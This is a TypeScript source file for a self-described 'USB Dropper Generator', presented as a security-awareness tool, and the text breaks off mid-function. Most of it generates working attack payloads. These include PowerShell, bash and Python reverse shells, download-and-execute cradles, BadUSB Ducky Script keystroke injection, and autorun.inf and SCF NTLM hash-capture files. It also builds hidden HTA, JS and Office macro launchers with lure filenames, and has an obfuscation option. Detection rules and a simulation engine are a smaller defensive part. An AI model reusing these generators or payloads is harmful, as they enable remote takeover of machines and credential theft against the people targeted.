/**
 * USB Dropper Generator - Attack Vector Simulator
 * SECURITI Enterprise Security Audit Platform
 * Port: 3124
 * 
 * Educational/Security Awareness Training Tool Only
 */

const PORT = 3124;

// ============================================================================
// TYPES & INTERFACES
// ============================================================================

interface BadUSBRequest {
  payloadType: 'powershell' | 'cmd' | 'download_execute' | 'reverse_shell' | 'credential_harvest';
  targetPlatform: 'windows' | 'linux' | 'macos';
  command?: string;
  downloadUrl?: string;
  listenerHost?: string;
  listenerPort?: number;
  obfuscate?: boolean;
  delay?: number;
}

interface AutorunRequest {
  attackType: 'inf' | 'scf' | 'lnk' | 'hta' | 'js';
  iconFile?: string;
  label?: string;
  command?: string;
  hidden?: boolean;
}

interface LNKRequest {
  targetPath: string;
  arguments?: string;
  workingDirectory?: string;
  iconLocation?: string;
  showCmd?: 'normal' | 'minimized' | 'hidden';
}

interface DocumentRequest {
  docType: 'word_macro' | 'excel_macro' | 'ppt_macro' | 'rtf_exploit' | 'pdf_js';
  macroType?: 'auto_open' | 'document_open' | 'on_close';
  payload?: string;
  templateId?: string;
}

interface DuckyScriptRequest {
  commands: string[];
  platform?: 'windows' | 'linux' | 'macos';
  defaultDelay?: number;
}

interface SimulationRequest {
  attackVector: string;
  targetEnvironment: 'corporate' | 'home' | 'public_kiosk' | 'air_gapped';
  userPrivileges: 'admin' | 'user' | 'guest';
  endpointProtection: string[];
  includeTimeline?: boolean;
}

interface RiskAssessmentRequest {
  vectorType: string;
  environmentFactors: {
    usbPortRestrictions: boolean;
    endpointProtection: boolean;
    userAwarenessTraining: boolean;
    networkSegmentation: boolean;
    deviceEncryption: boolean;
  };
  attackerSkillLevel: 'novice' | 'intermediate' | 'advanced' | 'expert';
}

// ============================================================================
// ATTACK VECTORS DATABASE
// ============================================================================

const attackVectors = [
  {
    id: 'badusb',
    name: 'BadUSB (HID Emulation)',
    category: 'Hardware-level',
    description: 'Reprograms USB device firmware to emulate keyboard/mouse, injecting keystrokes',
    difficulty: 'Medium',
    detectionRate: 'Low (15-25%)',
    mitreTechnique: 'T1200 - Hardware Additions',
    platforms: ['Windows', 'macOS', 'Linux'],
    prerequisites: ['Teensy/Rubber Ducky device', 'Physical access'],
    indicators: ['Unrecognized HID devices', 'Rapid keystroke patterns']
  },
  {
    id: 'autorun',
    name: 'USB Autorun/Autoplay',
    category: 'Configuration-based',
    description: 'Leverages autorun.inf or similar mechanisms to execute code on insertion',
    difficulty: 'Low',
    detectionRate: 'High (60-80%)',
    mitreTechnique: 'T1091 - Replication Through Removable Media',
    platforms: ['Windows (legacy)', 'Some Linux distros'],
    prerequisites: ['Autorun enabled (older systems)', 'Removable media'],
    indicators: ['Autorun.inf files', 'Unexpected process execution from USB paths']
  },
  {
    id: 'uac_bypass',
    name: 'UAC Bypass via USB',
    category: 'Privilege Escalation',
    description: 'Uses trusted binaries and USB paths to bypass User Account Control',
    difficulty: 'High',
    detectionRate: 'Medium (40-50%)',
    mitreTechnique: 'T1548.002 - Bypass UAC',
    platforms: ['Windows'],
    prerequisites: ['Write access to USB', 'UAC not set to Always Notify'],
    indicators: ['Elevated processes from removable media', 'Suspicious COM object registration']
  },
  {
    id: 'firmware_reprogramming',
    name: 'USB Firmware Reprogramming',
    category: 'Hardware-level',
    description: 'Modifies controller firmware for persistent malicious behavior',
    difficulty: 'Very High',
    detectionRate: 'Very Low (5-10%)',
    mitreTechnique: 'T1200 - Hardware Additions',
    platforms: ['All (device-dependent)'],
    prerequisites: ['Specific hardware knowledge', 'Flashing tools'],
    indicators: ['Firmware hash changes', 'Unexpected device capabilities']
  },
  {
    id: 'charging_station',
    name: 'Charging Station Data Theft',
    category: 'Physical/Social Engineering',
    description: 'Malicious charging stations that extract data or install malware via data pins',
    difficulty: 'Medium',
    detectionRate: 'Low (20-30%)',
    mitreTechnique: 'T1200 - Hardware Additions / T1530 - Data from Local System',
    platforms: ['Mobile devices', 'Any USB-C device'],
    prerequisites: ['Compromised charger/station', 'Victim plugs in device'],
    indicators: ['Unknown USB data connections', 'Data transfer during "charging"']
  },
  {
    id: 'copy_paste_leakage',
    name: 'USB Copy-Paste Data Leakage',
    category: 'Insider Threat / Accidental',
    description: 'Automated tools that copy sensitive data when USB is inserted',
    difficulty: 'Low',
    detectionRate: 'Variable (30-70%)',
    mitreTechnique: 'T1052.001 - Exfiltration over Removable Media',
    platforms: ['All'],
    prerequisites: ['USB write access', 'Automated script'],
    indicators: ['Bulk file copy operations', 'Access to sensitive directories']
  },
  {
    id: 'lnk_attack',
    name: 'Malicious LNK Shortcut',
    category: 'Social Engineering',
    description: 'Windows shortcut files that execute hidden commands when clicked',
    difficulty: 'Low',
    detectionRate: 'Medium (45-55%)',
    mitreTechnique: 'T1566.001 - Spearphishing Attachment',
    platforms: ['Windows'],
    prerequisites: ['User clicks LNK file', 'Icon spoofing capability'],
    indicators: ['LNK with PowerShell in target', 'Double extensions']
  },
  {
    id: 'scf_attack',
    name: 'SCF File Attack',
    category: 'Credential Harvesting',
    description: 'Windows SCF files trigger authentication to attacker-controlled servers',
    difficulty: 'Low',
    detectionRate: 'Medium (50-60%)',
    mitreTechnique: 'T1110.003 - Password Spraying / T1557.001 - LLMNR/NBT-NS Poisoning',
    platforms: ['Windows'],
    prerequisites: ['Network access', 'Responder/similar tool'],
    indicators: ['.scf files on shares', 'Authentication to unknown servers']
  }
];

// ============================================================================
// PAYLOAD TEMPLATES LIBRARY
// ============================================================================

const payloadTemplates = [
  {
    id: 'ps_reverse_shell',
    name: 'PowerShell Reverse Shell',
    category: 'Reverse Shell',
    platform: 'windows',
    language: 'powershell',
    template: `$client = New-Object System.Net.Sockets.TCPClient('{HOST}',{PORT});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`,
    description: 'Establishes reverse shell connection to specified host:port'
  },
  {
    id: 'ps_download_execute',
    name: 'PowerShell Download & Execute',
    category: 'Download & Execute',
    platform: 'windows',
    language: 'powershell',
    template: `IEX (New-Object Net.WebClient).DownloadString('{URL}')`,
    description: 'Downloads and executes PowerShell script from URL'
  },
  {
    id: 'ps_meterpreter',
    name: 'Meterpreter Payload',
    category: 'Framework Payload',
    platform: 'windows',
    language: 'powershell',
    template: `$e = New-Object -ComObject WScript.Shell;$e.Run('powershell -WindowStyle Hidden -enc {ENCODED_PAYLOAD}', 0)`,
    description: 'Executes encoded Meterpreter payload silently'
  },
  {
    id: 'cmd_download_cradle',
    name: 'CMD Download Cradle',
    category: 'Download & Execute',
    platform: 'windows',
    language: 'cmd',
    template: `cmd.exe /c powershell -exec bypass -c "IEX(New-Object Net.WebClient).DownloadString('{URL}')"`,
    description: 'CMD-based download cradle invoking PowerShell'
  },
  {
    id: 'bash_reverse_shell',
    name: 'Bash Reverse Shell',
    category: 'Reverse Shell',
    platform: 'linux',
    language: 'bash',
    template: `bash -i >& /dev/tcp/{HOST}/{PORT} 0>&1`,
    description: 'Standard bash reverse shell for Linux/macOS'
  },
  {
    id: 'python_reverse_shell',
    name: 'Python Reverse Shell',
    category: 'Reverse Shell',
    platform: 'cross-platform',
    language: 'python',
    template: `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{HOST}",{PORT}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'`,
    description: 'Cross-platform Python reverse shell'
  },
  {
    id: 'vba_downloader',
    name: 'VBA Macro Downloader',
    category: 'Document Macro',
    platform: 'windows',
    language: 'vba',
    template: `Private Sub Document_Open()\n    Dim shell As Object\n    Set shell = CreateObject("WScript.Shell")\n    shell.Run "powershell -exec bypass -c ""IEX(New-Object Net.WebClient).DownloadString('{URL}')""", 0\nEnd Sub`,
    description: 'VBA macro that downloads and executes payload on document open'
  },
  {
    id: 'hta_powershell',
    name: 'HTA PowerShell Launcher',
    category: 'HTA Attack',
    platform: 'windows',
    language: 'html/hta',
    template: `<html>\n<head>\n<script language="VBScript">\nSet objShell = CreateObject("Wscript.Shell")\nobjShell.Run "powershell -windowstyle hidden -enc {ENCODED}"\n</script>\n</head>\n<body>\n<div style="background-color: #f0f0f0; padding: 20px; text-align: center;">\n<h3>Loading content...</h3>\n<p>Please wait while the document loads.</p>\n</div>\n</body>\n</html>`,
    description: 'HTA file that launches PowerShell payload'
  },
  {
    id: 'ducky_powershell',
    name: 'Ducky Script - PowerShell Injection',
    category: 'BadUSB/Ducky Script',
    platform: 'windows',
    language: 'ducky_script',
    template: `DELAY 1000\nGUI r\nDELAY 500\nSTRING powershell -WindowStyle Hidden -Command "{PAYLOAD}"\nENTER`,
    description: 'Ducky Script for injecting PowerShell via BadUSB'
  },
  {
    id: 'inf_autorun',
    name: 'INF Autorun Configuration',
    category: 'Autorun',
    platform: 'windows',
    language: 'inf',
    template: `[Autorun]\nopen={EXECUTABLE}\nicon={ICON}\naction={LABEL}\nshell\\open\\command={EXECUTABLE}\nuseautoplay=1`,
    description: 'Standard Windows autorun.inf configuration'
  },
  {
    id: 'lnk_powershell',
    name: 'LNK PowerShell Shortcut',
    category: 'Shortcut Attack',
    platform: 'windows',
    language: 'binary_lnk',
    template: 'powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -File "{SCRIPT_PATH}"',
    description: 'Malicious LNK shortcut targeting PowerShell'
  },
  {
    id: 'scf_credential_harvester',
    name: 'SCF Credential Harvester',
    category: 'Credential Harvesting',
    platform: 'windows',
    language: 'scf',
    template: `[Shell]\nCommand=2\nIconFile=\\\\{ATTACKER_IP}\\share\\icon.ico\n[Taskbar]\nCommand=ToggleDesktop`,
    description: 'SCF file that triggers NTLM authentication to capture hashes'
  }
];

// ============================================================================
// DETECTION RULES DATABASE
// ============================================================================

const detectionRules = [
  {
    ruleId: 'USB001',
    name: 'BadUSB Rapid Keystroke Detection',
    severity: 'high',
    category: 'Behavioral Analysis',
    technique: 'T1200',
    description: 'Detects abnormally rapid keystroke sequences characteristic of HID injection attacks',
    indicators: [
      'Keystroke rate > 500 characters per second',
      'Consistent timing between keystrokes (machine-like)',
      'Commands typed without human error patterns'
    ],
    detectionLogic: 'Monitor keyboard input rates and compare against human typing benchmarks',
    mitigation: 'Implement input rate limiting, require physical confirmation for admin actions',
    falsePositiveRate: '5%'
  },
  {
    ruleId: 'USB002',
    name: 'Unauthorized USB Device Connection',
    severity: 'medium',
    category: 'Device Control',
    technique: 'T1200',
    description: 'Alerts on connection of USB devices not in approved allowlist',
    indicators: [
      'New USB device VID/PID not in database',
      'Device class change after initial enumeration',
      'Multiple device class descriptors detected'
    ],
    detectionLogic: 'Compare connected device identifiers against known-good database',
    mitigation: 'USB port control software, device allowlisting, hardware locks',
    falsePositiveRate: '10%'
  },
  {
    ruleId: 'USB003',
    name: 'Autorun.inf Execution Attempt',
    severity: 'critical',
    category: 'Process Monitoring',
    technique: 'T1091',
    description: 'Detects attempts to execute programs referenced in autorun.inf files',
    indicators: [
      'Process launch from removable media root',
      'Explorer.exe reading autorun.inf then launching child process',
      'Execution of .inf/.ini parsers from USB paths'
    ],
    detectionLogic: 'Hook CreateProcess calls originating from removable storage paths',
    mitigation: 'Disable autorun completely, application whitelisting, SRP/AppLocker',
    falsePositiveRate: '2%'
  },
  {
    ruleId: 'USB004',
    name: 'LNK File with Suspicious Target',
    severity: 'high',
    category: 'File Analysis',
    technique: 'T1566.001',
    description: 'Identifies LNK shortcuts containing command execution patterns',
    indicators: [
      'Target contains powershell.exe with encoded commands',
      'Arguments exceed normal length (>200 chars)',
      'Show window set to hidden/minimized with cmd/powershell'
    ],
    detectionLogic: 'Parse LNK binary format, analyze target path and arguments fields',
    mitigation: 'Email gateway filtering, attachment sandboxing, user training',
    falsePositiveRate: '8%'
  },
  {
    ruleId: 'USB005',
    name: 'Mass File Copy to Removable Media',
    severity: 'medium',
    category: 'Data Loss Prevention',
    technique: 'T1052.001',
    description: 'Detects bulk file operations targeting USB drives',
    indicators: [
      '>50 files copied within 60 seconds',
      'Sensitive file types (.docx, .xlsx, .pdf) to USB',
      'Copy operations outside business hours'
    ],
    detectionLogic: 'Monitor file system events for mass copy operations to removable volumes',
    mitigation: 'DLP solutions, USB encryption requirements, audit logging',
    falsePositiveRate: '15%'
  },
  {
    ruleId: 'USB006',
    name: 'SCF File Authentication Trigger',
    severity: 'high',
    category: 'Network Behavior',
    technique: 'T1557.001',
    description: 'Detects NTLM authentication attempts triggered by SCF files',
    indicators: [
      'NTLM auth to non-domain SMB share',
      'Authentication immediately after file access',
      'Response to \\server\share pattern in SCF'
    ],
    detectionLogic: 'Network monitoring for NTLM challenges to external IPs, SCF file creation alerts',
    mitigation: 'Block NTLM auth to external networks, SMB signing enforcement',
    falsePositiveRate: '5%'
  },
  {
    ruleId: 'USB007',
    name: 'USB Firmware Anomaly Detection',
    severity: 'critical',
    category: 'Hardware Integrity',
    technique: 'T1200',
    description: 'Identifies USB devices with unexpected firmware signatures',
    indicators: [
      'Device firmware hash differs from manufacturer reference',
      'Reported capabilities exceed device class standard',
      'Vendor ID matches legitimate product but behavior differs'
    ],
    detectionLogic: 'Maintain firmware hash database, perform behavioral analysis on device initialization',
    mitigation: 'Use only vendor-supplied cables/devices, USB security hubs with verification',
    falsePositiveRate: '3%'
  },
  {
    ruleId: 'USB008',
    name: 'Charging Station Data Pin Activity',
    severity: 'medium',
    category: 'Physical Security',
    technique: 'T1530',
    description: 'Detects data transfer occurring through supposedly charge-only connections',
    indicators: [
      'USB data pins active on charging-only ports',
      'MTP/PTP protocol negotiation during charging',
      'ADB/debugging interface activation'
    ],
    detectionLogic: 'Monitor USB port state machines, detect unauthorized protocol negotiations',
    mitigation: 'Data-blocking chargers, USB condoms/data blockers, physical inspection',
    falsePositiveRate: '10%'
  },
  {
    ruleId: 'USB009',
    name: 'UAC Bypass via Trusted Path',
    severity: 'critical',
    category: 'Privilege Escalation',
    technique: 'T1548.002',
    description: 'Detects UAC bypass attempts using trusted-directory elevation techniques',
    indicators: [
      'Elevated process launched from user-writable system location',
      'DLL injection into trusted binary from USB path',
      'COM object hijack using USB-sourced DLL'
    ],
    detectionLogic: 'Monitor process creation for trusted-path exploitation patterns',
    mitigation: 'Always-notify UAC setting, application control policies',
    falsePositiveRate: '4%'
  },
  {
    ruleId: 'USB010',
    name: 'Document Macro from USB Source',
    severity: 'high',
    category: 'Malware Analysis',
    technique: 'T1203',
    description: 'Flags Office documents with macros opened from removable media',
    indicators: [
      '.docm/.xlsm/.pptm opened from USB drive',
      'Macro execution enabled for USB-sourced document',
      'VBA project containing download/execution patterns'
    ],
    detectionLogic: 'Integrate Office macro logging with source path tracking',
    mitigation: 'Block macros by default, sandbox document opening, email gateway scanning',
    falsePositiveRate: '12%'
  }
];

// ============================================================================
// PAYLOAD GENERATORS
// ============================================================================

function generateBadUSBPayload(req: BadUSBRequest): { payload: string; duckyScript: string; explanation: string } {
  let payload = '';
  let duckyScript = '';
  
  const delay = req.delay || 500;

  switch (req.payloadType) {
    case 'powershell':
      if (req.command) {
        payload = req.command;
      } else if (req.downloadUrl) {
        payload = `powershell -WindowStyle Hidden -ExecutionPolicy Bypass -Command "IEX (New-Object Net.WebClient).DownloadString('${req.downloadUrl}')"`;
      } else if (req.listenerHost && req.listenerPort) {
        payload = generateReverseShellPayload('powershell', req.listenerHost, req.listenerPort);
      } else {
        payload = 'powershell -WindowStyle Hidden -Command "Write-Host \'Hello from BadUSB\'"';
      }
      
      duckyScript = `DELAY ${delay}
GUI r
DELAY 500
STRING ${payload}
ENTER`;
      break;

    case 'cmd':
      payload = req.command || 'cmd.exe /c echo BadUSB Test > %TEMP%\\test.txt';
      duckyScript = `DELAY ${delay}
GUI r
DELAY 300
STRING cmd
DELAY 500
STRING ${payload}
ENTER`;
      break;

    case 'download_execute':
      const url = req.downloadUrl || 'http://example.com/payload.ps1';
      payload = `powershell -WindowStyle Hidden -ExecutionPolicy Bypass -Command "IEX (New-Object Net.WebClient).DownloadString('${url}')"`;
      duckyScript = `DELAY ${delay}
GUI r
DELAY 400
STRING powershell -WindowStyle Hidden -ExecutionPolicy Bypass -Command "IEX (New-Object Net.WebClient).DownloadString('${url}')"
ENTER`;
      break;

    case 'reverse_shell':
      const host = req.listenerHost || '192.168.1.100';
      const port = req.listenerPort || 4444;
      payload = generateReverseShellPayload('powershell', host, port);
      duckyScript = `DELAY ${delay}
GUI r
DELAY 400
STRING powershell -WindowStyle Hidden -Command "${payload}"
ENTER`;
      break;

    case 'credential_harvest':
      payload = `powershell -WindowStyle Hidden -Command "$cred = Get-Credential; $cred.Password | ConvertFrom-SecureString | Out-File $env:TEMP\\creds.txt"`;
      duckyScript = `DELAY ${delay}
GUI r
DELAY 400
STRING powershell -WindowStyle Hidden -Command "$cred = Get-Credential"
ENTER`;
      break;
  }

  if (req.obfuscate) {
    payload = obfuscatePayload(payload);
    // Update ducky script with obfuscated payload
    const lines = duckyScript.split('\n');
    for (let i = 0; i < lines.length; i++) {
      if (lines[i].startsWith('STRING ')) {
        lines[i] = 'STRING ' + payload;
      }
    }
    duckyScript = lines.join('\n');
  }

  return {
    payload,
    duckyScript,
    explanation: generateExplanation('badusb', req.payloadType)
  };
}

function generateReverseShellPayload(type: string, host: string, port: number): string {
  switch (type) {
    case 'powershell':
      return `$client = New-Object System.Net.Sockets.TCPClient('${host}',${port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`;
    case 'bash':
      return `bash -i >& /dev/tcp/${host}/${port} 0>&1`;
    case 'python':
      return `import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${host}",${port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])`;
    default:
      return '';
  }
}

function generateAutorunPayload(req: AutorunRequest): { content: string; filename: string; explanation: string } {
  let content = '';
  let filename = '';

  switch (req.attackType) {
    case 'inf':
      filename = 'autorun.inf';
      content = `[Autorun]
open=${req.command || 'setup.exe'}
icon=${req.iconFile || 'drive.ico'}
action=${req.label || 'Open folder to view files'}
shell\\open\\command=${req.command || 'setup.exe'}
shell\\open=Open
shell\\open\\icon=${req.iconFile || 'drive.ico'}
useautoplay=1
label=${req.label || 'USB Drive'}
`;
      break;

    case 'scf':
      filename = 'desktop.ini';
      content = `[Shell]
Command=2
IconFile=\\\\${req.command || '192.168.1.100'}\\share\\icon.ico
[Taskbar]
Command=ToggleDesktop
`;
      break;

    case 'lnk':
      filename = 'ClickMe.lnk';
      content = generateLNKContent({
        targetPath: req.command || 'powershell.exe',
        arguments: '-WindowStyle Hidden -ExecutionPolicy Bypass -Command "Write-Host Test"',
        showCmd: 'hidden'
      });
      break;

    case 'hta':
      filename = 'document.hta';
      content = `<html>
<head>
<HTA:APPLICATION APPLICATIONNAME="Document Viewer" ICON="document.ico" WINDOWSTATE="minimize" SHOWINTASKBAR="no" BORDER="none">
<script language="VBScript">
Sub WindowOnLoad()
    Dim objShell
    Set objShell = CreateObject("WScript.Shell")
    objShell.Run "${req.command || 'powershell -WindowStyle Hidden -Command \"Write-Host Hello\"'}", 0
    Self.Close
End Sub
WindowOnLoad
</script>
</head>
<body>
<p>Loading...</p>
</body>
</html>`;
      break;

    case 'js':
      filename = 'update.js';
      content = `var shell = new ActiveXObject("WScript.Shell");
shell.run("${req.command || 'powershell -WindowStyle Hidden -Command \"Write-Host Hello\"'}", 0);
WScript.Quit();`;
      break;
  }

  return {
    content,
    filename,
    explanation: generateExplanation('autorun', req.attackType)
  };
}

function generateLNKContent(req: LNKRequest): string {
  // Simplified LNK representation (actual LNK is binary format)
  return `=== MALICIOUS LNK SHORTCUT ===
Target: ${req.targetPath}
Arguments: ${req.arguments || '(none)'}
Working Directory: ${req.workingDirectory || '%USERPROFILE%'}
Icon Location: ${req.iconLocation || '%SystemRoot%\\system32\\SHELL32.dll,13'}
Show Command: ${req.showCmd || 'normal'}

NOTE: Actual LNK files are binary format. This is a representation.
The real LNK would contain:
- GUID: {00021401-0000-0000-c000-000000000046}
- Flags: HasLinkTargetIDList | HasLinkInfo | IsUnicode
- ShowCmd: ${req.showCmd === "hidden" ? "0 (SW_HIDE)" : "1 (SW_NORMAL)"}
- HotKey: 0x0000
- File attributes: 00000000H
`;
}

function generateDocumentPayload(req: DocumentRequest): { content: string; filename: string; explanation: string } {
  let content = '';
  let filename = '';

  switch (req.docType) {
    case 'word_macro':
      filename = 'Important_Document.docm';
      content = generateVBAMacro(req.macroType || 'document_open', req.payload);
      break;

    case 'excel_macro':
      filename = 'Financial_Report.xlsm';
      content = generateExcelMacro(req.payload);
      break;

    case 'ppt_macro':
      filename = 'Presentation.pptm';
      content = generatePPTMacro(req.payload);
      break;

    case 'rtf_exploit':
      filename = 'Document.rtf';
      content = generateRTFTemplate();
      break;

    case 'pdf_js':
      filename = 'Invoice.pdf';
      content = generatePDFJSContent(req.payload);
      break;
  }

  return {
    content,
    filename,
    explanation: generateExplanation('document', req.docType)
  };
}

function generateVBAMacro(eventType: string, customPayload?: string): string {
  const payload = customPayload || 
    'Dim shell As Object\n    Set shell = CreateObject("WScript.Shell")\n    shell.Run "powershell -WindowStyle Hidden -Command ""Write-Host \'Macro executed successfully\'"""';

  return `'=== VBA MACRO FOR EDUCATIONAL PURPOSES ===
' This demonstrates how malicious macros work
' NEVER run untrusted macros in real documents

Option Explicit

Private Sub Document_${eventType.replace('_', ' ').replace(/\w\S*/g, txt => txt.charAt(0).toUpperCase() + txt.substr(1).toLowerCase()).replace(' ', '')}()
    On Error Resume Next
    
    ' Malicious payload execution
    ${payload}
    
End Sub

' Additional evasion techniques often used:
' - String concatenation to avoid signature detection
' - Sleep/timer delays to evade sandboxes
' - Environment checks before execution
' - Base64 encoding of commands
`;
}

function generateExcelMacro(customPayload?: string): string {
  const payload = customPayload || 'shell.Run "powershell -WindowStyle Hidden -Command ""Write-Host Excel Macro Executed"""';
  
  return `'=== EXCEL VBA MACRO ===
Private Sub Workbook_Open()
    On Error Resume Next
    Dim shell As Object
    Set shell = CreateObject("WScript.Shell")
    ${payload}, 0
End Sub
`;
}

function generatePPTMacro(customPayload?: string): string {
  const payload = customPayload || 'shell.Run "powershell -WindowStyle Hidden -Command ""Write-Host PPT Macro Executed"""';
  
  return `'=== POWERPOINT VBA MACRO ===
Private Sub OnSlideShowPageChange()
    On Error Resume Next
    If ActivePresentation.SlideShowWindow.View.CurrentSlidePosition = 1 Then
        Dim shell As Object
        Set shell = CreateObject("WScript.Shell")
        ${payload}, 0
    End If
End Sub
`;
}

function generateRTFTemplate(): string {
  return `{\\rtf1\\ansi\\deff0 {\\fonttbl {\\f0 Times New Roman;}}
\\f0\\fs48 
{\\*\\object\\objautlink\\objclass Package\\rsltpict\\objw100\\objh100
{\\*\\data SectionOfRTFExploitTemplate}
}
This RTF file demonstrates the structure used in CVE-2017-11882 type exploits.
Actual exploits embed OLE objects with malformed structures.
}`;
}

function generatePDFJSContent(customPayload?: string): string {
  const payload = customPayload || 'app.execShell("cmd", ["/c", "echo PDF JS executed"]);';
  
  return `%PDF-1.4
1 0 obj
<< /Type /Catalog /Pages 2 0 R >>
endobj

2 0 obj
<< /Type /Pages /Kids [3 0 R] /Count 1 >>
endobj

3 0 obj
<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>
endobj

% JavaScript action (would be embedded in actual PDF)
% ${payload}

% Note: Modern PDF readers disable JS by default
% This is for educational demonstration only
xref
trailer
<< /Size 4 /Root 1 0 R >>
%%EOF
`;
}

function convertToDuckyScript(req: DuckyScriptRequest): { script: string; lineCount: number; estimatedTime: string } {
  let script = '';
  
  if (req.defaultDelay && req.defaultDelay > 0) {
    script += `DEFAULT_DELAY ${req.defaultDelay}\n`;
  }

  for (const cmd of req.commands) {
    // Parse and convert commands to proper Ducky Script syntax
    const upperCmd = cmd.toUpperCase().trim();
    
    if (upperCmd.startsWith('DELAY ')) {
      script += `${upperCmd}\n`;
    } else if (upperCmd.startsWith('STRING ') || upperCmd.startsWith('string ')) {
      script += `${cmd}\n`;
    } else if (['ENTER', 'CTRL-SHIFT-ENTER', 'DELETE', 'ESC', 'HOME', 'END', 'PAGEUP', 'PAGEDOWN', 'UP', 'DOWN', 'LEFT', 'RIGHT', 'TAB', 'SPACE', 'PRINTSCREEN', 'PAUSE', 'BREAK', 'INSERT', 'F1-F12'].some(k => upperCmd === k || upperCmd.startsWith(k + ' '))) {
      script += `${upperCmd}\n`;
    } else if (upperCmd.startsWith('GUI ') || upperCmd.startsWith('CTRL') || upperCmd.startsWith('ALT') || upperCmd.startsWith('SHIFT')) {
      script += `${upperCmd}\n`;
    } else {
      // Treat as STRING if no prefix
      script += `STRING ${cmd}\n`;
    }
  }

  // Calculate estimated execution time
  const delays = script.match(/DELAY (\d+)/g) || [];
  const totalDelayMs = delays.reduce((sum, d) => sum + parseInt(d.match(/\d+/)?.[0] || '0'), 0);
  const stringLines = (script.match(/^STRING/gm) || []).length;
  const estimatedSeconds = Math.ceil((totalDelayMs + stringLines * 50) / 1000);

  return {
    script,
    lineCount: script.split('\n').filter(l => l.trim()).length,
    estimatedTime: `${estimatedSeconds}s (~${Math.ceil(estimatedSeconds / 60)} min with safety margins)`
  };
}

// ============================================================================
// SIMULATION ENGINE
// ============================================================================

function simulateAttack(req: SimulationRequest): {
  timeline: Array<{ phase: string; time: string; action: string; detectionChance: string }>;
  successProbability: number;
  riskScore: number;
  recommendations: string[];
} {
  const vector = attackVectors.find(v => v.id === req.attackVector) || attackVectors[0];
  const timeline: Array<{ phase: string; time: string; action: string; detectionChance: string }> = [];
  
  // Base probabilities based on environment
  const envModifiers: Record<string, { detectionBonus: number; successPenalty: number }> = {
    corporate: { detectionBonus: 25, successPenalty: 20 },
    home: { detectionBonus: -10, successPenalty: 0 },
    public_kiosk: { detectionBonus: -20, successPenalty: -10 },
    air_gapped: { detectionBonus: -15, successPenalty: 30 }
  };

  const privModifiers: Record<string, { detectionBonus: number; successPenalty: number }> = {
    admin: { detectionBonus: -5, successPenalty: -15 },
    user: { detectionBonus: 0, successPenalty: 0 },
    guest: { detectionBonus: 10, successPenalty: 25 }
  };

  const envMod = envModifiers[req.targetEnvironment] || envModifiers.corporate;
  const privMod = privModifiers[req.userPrivileges] || privModifiers.user;
  
  // EP impact
  const epImpact = req.endpointProtection.length * 8;

  // Build attack timeline based on vector type
  const baseDetection = parseInt(vector.detectionRate.split('-')[0]) || 50;
  
  switch (req.attackVector) {
    case 'badusb':
      timeline.push(
        { phase: 'Initial Access', time: 'T+0s', action: 'USB device inserted into target system', detectionChance: '5%' },
        { phase: 'Enumeration', time: 'T+2s', action: 'Device enumerates as HID keyboard', detectionChance: '10%' },
        { phase: 'Payload Delivery', time: 'T+3-10s', action: 'Keystroke injection begins', detectionChance: '20%' },
        { phase: 'Execution', time: 'T+10-15s', action: 'Command executed via Run dialog/Terminal', detectionChance: baseDetection + '%' },
        { phase: 'Post-Exploitation', time: 'T+15s+', action: 'Payload establishes persistence/callback', detectionChance: (baseDetection + 15) + '%' }
      );
      break;

    case 'autorun':
      timeline.push(
        { phase: 'Delivery', time: 'T+0s', action: 'USB drive inserted with malicious autorun.inf', detectionChance: '5%' },
        { phase: 'Trigger', time: 'T+1-3s', action: 'OS reads autorun configuration', detectionChance: '30%' },
        { phase: 'Execution', time: 'T+3-5s', action: 'Payload launches from USB path', detectionChance: baseDetection + '%' },
        { phase: 'Callback', time: 'T+5-10s', action: 'Malware connects to C2 server', detectionChance: (baseDetection + 20) + '%' }
      );
      break;

    case 'lnk_attack':
      timeline.push(
        { phase: 'Delivery', time: 'T+0s', action: 'User receives/samples USB drive', detectionChance: '0%' },
        { phase: 'Curiosity', time: 'Variable', action: 'User browses drive contents', detectionChance: '0%' },
        { phase: 'Engagement', time: 'Variable', action: 'User clicks on enticing LNK file', detectionChance: '15%' },
        { phase: 'Execution', time: 'T+0s', action: 'Hidden command executes', detectionChance: baseDetection + '%' },
        { phase: 'Payload', time: 'T+1-5s', action: 'Secondary payload downloaded/executed', detectionChance: (baseDetection + 10) + '%' }
      );
      break;

    case 'copy_paste_leakage':
      timeline.push(
        { phase: 'Preparation', time: 'T-Varies', action: 'Attacker prepares automated exfil script', detectionChance: '5%' },
        { phase: 'Insertion', time: 'T+0s', action: 'USB drive inserted into target machine', detectionChance: '10%' },
        { phase: 'Discovery', time: 'T+1-2s', action: 'Script identifies valuable file locations', detectionChance: '15%' },
        { phase: 'Exfiltration', time: 'T+5-60s', action: 'Files copied to USB drive', detectionChance: baseDetection + '%' },
        { phase: 'Removal', time: 'T+Variable', action: 'USB drive removed with stolen data', detectionChance: '20%' }
      );
      break;

    default:
      timeline.push(
        { phase: 'Initial Access', time: 'T+0s', action: 'Attack initiated via USB vector', detectionChance: '10%' },
        { phase: 'Execution', time: 'T+5s', action: 'Payload executes on target', detectionChance: baseDetection + '%' },
